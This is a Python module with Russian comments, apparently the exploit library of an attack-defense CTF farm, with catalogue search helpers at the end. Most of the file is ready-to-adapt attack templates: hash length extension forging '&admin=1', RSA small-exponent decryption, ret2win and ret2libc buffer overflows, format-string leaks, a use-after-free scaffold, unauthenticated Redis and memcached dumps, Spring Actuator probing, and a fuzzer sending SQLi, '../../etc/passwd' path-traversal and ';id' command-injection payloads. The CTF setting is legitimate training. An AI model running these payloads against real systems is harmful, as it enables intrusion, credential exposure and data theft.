KNOWN_DATA = DATA.get('data', b'user=guest')           # TODO
KNOWN_SIG = DATA.get('sig', '')                        # TODO: известная подпись
APPEND = b'&admin=1'                                   # что дописываем
print('length extension: пересчитайте H(secret||data||pad||append) и отправьте', file=sys.stderr)
emit(http('/api?data=%s&sig=%s' % (urllib.parse.quote(KNOWN_DATA), KNOWN_SIG)))
'''),
    _entry('crypto-rsa-weak', 'RSA: малый e / общий модуль', 'crypto', 'crypto', '',
           ['rsa', 'math', 'crypto'],
           'Малая экспонента e=3 без паддинга → корень из шифртекста. Общий модуль/близкие простые → '
           'факторизация. Шаблон берёт c,n,e из ATTACK_DATA и считает e-й корень.',
           r'''c = int(DATA.get('c', 0)); n = int(DATA.get('n', 0)); e = int(DATA.get('e', 3))
def iroot(x, k):
    hi = 1
    while hi ** k < x:
        hi <<= 1
    lo = hi >> 1
    while lo < hi:
        mid = (lo + hi) // 2
        if mid ** k < x:
            lo = mid + 1
        else:
            hi = mid
    return lo
if c and e <= 5:
    m = iroot(c, e)
    for val in (m, m + 1):
        try:
            emit(bytes.fromhex('%x' % val).decode('utf-8', 'replace'))
        except Exception:
            pass
''', head=TCP),
    _entry('crypto-key-in-source', 'Ключ в исходнике → дешифровка флагов', 'crypto', 'crypto', '',
           ['key-leak', 'aes', 'source', 'crypto'],
           'Статический ключ/IV зашит в коде (найден через LFI/.git). Шаблон дешифрует перехваченные '
           'хранимые флаги. Подставьте ключ и режим из исходника.',
           r'''# Нужен python-пакет шифра? Для AES используйте перехват + свой расшифровщик вне фермы,
# либо повторите алгоритм на stdlib (RC4/XOR часто хватает в играх).
KEY = DATA.get('key', b'CHANGE_ME_16BYTE')             # TODO: ключ из исходника
blob = base64.b64decode(DATA.get('ct', ''))
# Пример XOR-потока (замените на реальный алгоритм сервиса):
out = bytes(b ^ KEY[i % len(KEY)] for i, b in enumerate(blob)) if blob else b''
emit(out.decode('utf-8', 'replace'))
''', head=TCP),
    # ------------------------------------------------------------------ pwn / binary
    _entry('pwn-ret2win', 'Pwn: переполнение стека → ret2win', 'binary', 'bof', '',
           ['pwn', 'bof', 'stack', 'ret2win', 'binary'],
           'Классическое переполнение буфера: перезаписываем адрес возврата на функцию, печатающую '
           'флаг. Узнайте смещение и адрес win() (из бинаря).',
           r'''OFFSET = 72                                  # TODO: смещение до адреса возврата
WIN = 0x401236                                         # TODO: адрес функции win()
r = Remote()
r.recv_until(':')                                      # TODO: подсказка-приглашение
payload = b'A' * OFFSET + p64(WIN)
r.sendline(payload)
r.interact_flag()
''', head=PWN),
    _entry('pwn-ret2libc', 'Pwn: ret2libc (system("/bin/sh"))', 'binary', 'bof', '',
           ['pwn', 'bof', 'ret2libc', 'rop', 'binary'],
           'Нет win()-функции — утечкой адреса libc считаем базу и строим ret2libc в system("/bin/sh"). '
           'Шаблон задаёт гаджеты и смещения.',
           r'''OFFSET = 72                                  # TODO
POP_RDI = 0x4012a3                                     # TODO: gadget pop rdi; ret
PUTS_PLT = 0x401030; PUTS_GOT = 0x404018; MAIN = 0x401176  # TODO
r = Remote()
r.recv_until(':')
leak = b'A' * OFFSET + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(MAIN)
r.sendline(leak)
line = r.recv_until('\n')
print('leak:', line[:8].hex(), file=sys.stderr)        # далее: libc base, system, /bin/sh
r.interact_flag()
''', head=PWN),
    _entry('pwn-format-string', 'Pwn: форматная строка (утечка/запись)', 'binary', 'fmt', '',
           ['pwn', 'format-string', 'leak', 'binary'],
           'printf(user) без формата — читаем стек через %p/%s и перезаписываем GOT через %n. Шаблон '
           'тянет флаг со стека и ищет позицию.',
           r'''r = Remote()
r.recv_until(':')
r.sendline('|'.join('%%%d$p' % i for i in range(1, 30)))   # утечка стека
blob = r.recv_until('\n')
print('stack leak:', blob[:200], file=sys.stderr)
# Часто флаг лежит строкой на стеке — попробуем %s по позициям
for i in range(1, 30):
    rr = Remote(); rr.recv_until(':'); rr.sendline('%%%d$s' % i)
    rr.interact_flag()
''', head=PWN),
    _entry('pwn-heap-uaf', 'Pwn: use-after-free (каркас)', 'binary', 'bof', '',
           ['pwn', 'heap', 'uaf', 'binary'],
           'Каркас для кучи: alloc/free/edit по меню. Освобождаем, переиспользуем чанк и '
           'перенаправляем указатель. Правьте под меню и размеры сервиса.',
           r'''r = Remote()
def menu(choice):
    r.recv_until('>'); r.sendline(str(choice))         # TODO: формат меню
def alloc(idx, size, data):
    menu(1); r.recv_until(':'); r.sendline(str(idx)); r.recv_until(':'); r.sendline(str(size)); r.recv_until(':'); r.send(data)
def free(idx):
    menu(2); r.recv_until(':'); r.sendline(str(idx))
# TODO: цепочка alloc/free/edit под конкретный сервис, затем:
r.interact_flag()
''', head=PWN),
    # ------------------------------------------------------------------ сетевые сервисы
    _entry('misc-redis-unauth', 'Redis без пароля: дамп ключей', 'misc', 'auth', '',
           ['redis', 'nosql', 'unauth', 'misc'],
           'Открытый Redis отдаёт данные без аутентификации. Шаблон перебирает ключи и читает '
           'значения протоколом RESP. Правьте PORT (6379).',
           r'''def cmd(*args):
    out = b'*%d\r\n' % len(args)
    for a in args:
        a = a if isinstance(a, bytes) else str(a).encode()
        out += b'$%d\r\n%s\r\n' % (len(a), a)
    return out
blob = talk([cmd('KEYS', '*')], recv_timeout=4)
keys = re.findall(rb'\$\d+\r\n([^\r]+)', blob)
emit(blob)
for k in keys[:200]:
    emit(talk([cmd('GET', k), cmd('HGETALL', k)], recv_timeout=2))
''', head=TCP.replace("PORT = 9000", "PORT = 6379")),
    _entry('misc-memcached-dump', 'Memcached: дамп элементов', 'misc', 'auth', '',
           ['memcached', 'unauth', 'misc'],
           'Открытый memcached позволяет выгрузить ключи и значения текстовым протоколом. Шаблон '
           'перебирает слэбы и читает значения. Порт 11211.',
           r'''blob = talk(['stats items', 'stats slabs'], recv_timeout=3)
slabs = set(re.findall(rb'items:(\d+):', blob))
for s in list(slabs)[:40]:
    dump = talk([b'stats cachedump %s 100\r\n' % s], recv_timeout=2)
    for key in re.findall(rb'ITEM (\S+) ', dump):
        emit(talk([b'get %s\r\n' % key], recv_timeout=2))
''', head=TCP.replace("PORT = 9000", "PORT = 11211")),
    _entry('misc-exposed-actuator', 'Spring Actuator / debug-ручки', 'web', 'debug',
           'CVE-2022-22963', ['spring', 'actuator', 'debug', 'leak', 'web'],
           'Открытые служебные ручки (actuator/env, heapdump, admin-панели) раскрывают конфиги, '
           'секреты и иногда дают RCE. Шаблон обходит типовые пути.',
           r'''for p in ('/actuator/env', '/actuator/health', '/actuator/heapdump', '/actuator/mappings',
          '/env', '/dump', '/trace', '/jolokia/list', '/debug/vars'):
    emit(http(p))
'''),
    _entry('recon-flag-sweep', 'Разведка: веер по типовым путям', 'web', 'misc', '',
           ['recon', 'sweep', 'discovery', 'web'],
           'Быстрый обход множества типовых путей сразу по флаг-формату — удобно как первый заход на '
           'незнакомый веб-сервис, чтобы понять, где искать.',
           r'''PATHS = ['/', '/flag', '/flag.txt', '/api/flag', '/admin', '/debug', '/status',
         '/api/notes', '/api/users', '/files', '/uploads/', '/static/flag.txt',
         '/backup', '/.git/HEAD', '/.env', '/api/v1/', '/metrics', '/robots.txt']
for p in PATHS:
    emit(http(p))
'''),
    _entry('recon-param-fuzz', 'Разведка: фаззинг параметра на уязвимости', 'web', 'misc', '',
           ['recon', 'fuzz', 'discovery', 'web'],
           'Прогоняет один параметр через набор нагрузок (SQLi, LFI, SSTI, XSS-маркер) и подсвечивает '
           'подозрительные отклики. Помогает быстро классифицировать уязвимость.',
           r'''ENDPOINT, PARAM = '/item', 'id'              # TODO
PROBES = {"SQLi": "1'", "LFI": "../../../../etc/passwd", "SSTI": "{{7*7}}",
          "cmd": ";id", "int": "99999999999"}
for label, payload in PROBES.items():
    body = http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(payload)))
    marks = {'SQLi': ('sql', 'syntax'), 'LFI': ('root:', 'daemon:'), 'SSTI': ('49',),
             'cmd': ('uid=', 'gid='), 'int': ('traceback', 'overflow')}
    if any(m in body.lower() for m in marks.get(label, ())):
        print('ПОДОЗРЕНИЕ %s: %s' % (label, payload), file=sys.stderr)
    emit(body)
'''),
]

# Быстрый индекс по slug и проверка уникальности при импорте модуля.
BY_SLUG = {}
for _item in LIBRARY:
    if _item['slug'] in BY_SLUG:
        raise ValueError('дубликат slug в каталоге: ' + _item['slug'])
    BY_SLUG[_item['slug']] = _item


def _haystack(item):
    return ' '.join([item['slug'], item['name'], item['description'], item['vuln_class'],
                     item['cve'], item['service'], ' '.join(item['tags'])]).casefold()


def summary(item):
    """Запись каталога без тела кода — для списка и поиска."""
    return {'slug': item['slug'], 'name': item['name'], 'service': item['service'],
            'vuln_class': item['vuln_class'], 'cve': item['cve'], 'tags': item['tags'],
            'description': item['description']}


def search(query='', service='', vuln_class='', cve='', limit=500):
    """Поиск по каталогу. Пустые фильтры не ограничивают выдачу."""
    terms = [t for t in re.split(r'\s+', (query or '').casefold().strip()) if t]
    out = []
    for item in LIBRARY:
        if service and item['service'] != service:
            continue
        if vuln_class and item['vuln_class'] != vuln_class:
            continue
        if cve and cve.casefold() not in item['cve'].casefold():
            continue
        hay = _haystack(item)
        if terms and not all(term in hay for term in terms):
            continue
        out.append(summary(item))
        if len(out) >= limit:
            break
    return out


def get(slug):
    return BY_SLUG.get(slug)


def facets():
    """Списки значений для фильтров интерфейса и счётчики."""
    services, classes, cves = {}, {}, set()
    for item in LIBRARY:
        services[item['service']] = services.get(item['service'], 0) + 1
        classes[item['vuln_class']] = classes.get(item['vuln_class'], 0) + 1
        if item['cve']:
            cves.add(item['cve'])
    return {'total': len(LIBRARY), 'services': services, 'vuln_classes': classes,
            'cves': sorted(cves)}
